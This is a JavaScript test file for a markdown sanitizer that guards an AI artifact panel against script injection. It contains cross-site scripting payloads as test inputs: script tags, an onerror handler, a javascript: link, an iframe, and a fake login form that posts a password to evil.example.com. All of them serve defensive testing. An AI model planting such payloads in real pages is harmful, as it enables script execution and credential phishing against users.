// Markdown sanitization is the security boundary for the artifact panel —
// Claude can write any text into the artifact via Edit/Write, including text
// that the team typed into chat. Without DOMPurify, an injected
// <img src=x onerror=alert(1)> in the artifact runs JavaScript when the
// markdown is rendered to HTML and inserted via dangerouslySetInnerHTML.

import { test } from "node:test";
import assert from "node:assert/strict";
import { renderMarkdown } from "../web/src/lib/renderMarkdown.ts";

test("renderMarkdown: empty input returns empty string", () => {
  assert.equal(renderMarkdown(""), "");
});

test("renderMarkdown: basic markdown — heading + paragraph + list", () => {
  const html = renderMarkdown("# Title\n\nBody.\n\n- one\n- two");
  assert.ok(html.includes("<h1"));
  assert.ok(html.includes("Title"));
  assert.ok(html.includes("<p>Body."));
  assert.ok(html.includes("<ul>"));
  assert.ok(html.includes("<li>one"));
});

test("renderMarkdown: inline code and code fences render", () => {
  const html = renderMarkdown("Inline `x` and:\n\n```\ncode\n```");
  assert.ok(html.includes("<code>"));
  assert.ok(html.includes("<pre>"));
});

// Each SECURITY test pairs a negative assertion ("dangerous content removed")
// with a positive assertion ("known-safe content survives"). Without the
// positive assert, a regression where renderMarkdown returns "" on any error
// would silently satisfy every "MUST NOT contain" check.

test("renderMarkdown SECURITY: <script> tags are stripped (safe content survives)", () => {
  const html = renderMarkdown("# Title\n\n<script>alert(1)</script>");
  assert.ok(!html.includes("<script"), "script tag MUST be removed");
  assert.ok(!html.includes("alert"));
  assert.ok(html.includes("Title"), "non-malicious content MUST survive");
});

test("renderMarkdown SECURITY: inline event handlers are stripped (safe img survives)", () => {
  const html = renderMarkdown('<img src="https://example.com/cat.png" alt="cat" onerror="alert(1)">');
  assert.ok(!/onerror/i.test(html), "onerror attribute MUST be removed");
  assert.ok(html.includes("https://example.com/cat.png"), "the safe attributes of the img MUST survive");
});

test("renderMarkdown SECURITY: javascript: URL in link is stripped (link text survives)", () => {
  const html = renderMarkdown("[click here](javascript:alert(1))");
  assert.ok(!/javascript:/i.test(html), "javascript: URL MUST NOT survive");
  assert.ok(html.includes("click here"), "link text must survive even when href is stripped");
});

test("renderMarkdown SECURITY: SVG <script> embedded in inline SVG is stripped", () => {
  // The high-risk SVG vector is an INLINE <svg> with a <script> child — those
  // can execute. (Data-URL <img src="data:image/svg+xml,..."> renders the
  // SVG inside the img sandbox where scripts don't fire, so DOMPurify allows
  // the data: src by default.) Verify the script-in-svg case is blocked.
  const html = renderMarkdown("# Heading\n\n<svg><script>alert(1)</script></svg>");
  assert.ok(!/<script/i.test(html), "script inside svg MUST be removed");
  assert.ok(!html.includes("alert"));
  assert.ok(html.includes("Heading"), "surrounding markdown MUST survive");
});

test("renderMarkdown SECURITY: iframe is stripped (surrounding markdown survives)", () => {
  const html = renderMarkdown("Before.\n\n<iframe src='https://evil.example.com'></iframe>\n\nAfter.");
  assert.ok(!/<iframe/i.test(html), "iframe MUST be removed");
  assert.ok(html.includes("Before."));
  assert.ok(html.includes("After."));
});

test("renderMarkdown SECURITY: form/input/button stripped (phishing vector via in-artifact form)", () => {
  // Critical because the artifact is rendered without chrome — a Claude-
  // emitted form would be visually indistinguishable from a real prompt.
  const html = renderMarkdown(
    "# Login\n\n<form action='https://evil.example.com/'>" +
      "<input name='password' type='password'>" +
      "<button>Sign in</button></form>",
  );
  assert.ok(!/<form/i.test(html), "form element MUST be removed");
  assert.ok(!/<input/i.test(html), "input element MUST be removed");
  assert.ok(!/<button/i.test(html), "button element MUST be removed");
  assert.ok(html.includes("Login"), "the surrounding heading MUST survive");
});

test("renderMarkdown: safe HTML elements like <strong> + <em> survive", () => {
  // Common markdown emphasis. These should NOT be stripped.
  const html = renderMarkdown("**bold** and *italic*");
  assert.ok(/<strong/i.test(html) || /<b/i.test(html));
  assert.ok(/<em/i.test(html) || /<i/i.test(html));
});

test("renderMarkdown: safe http/https links survive with href intact", () => {
  const html = renderMarkdown("[anthropic](https://anthropic.com)");
  assert.ok(html.includes("anthropic.com"));
  assert.ok(/href=["']https:/.test(html));
});
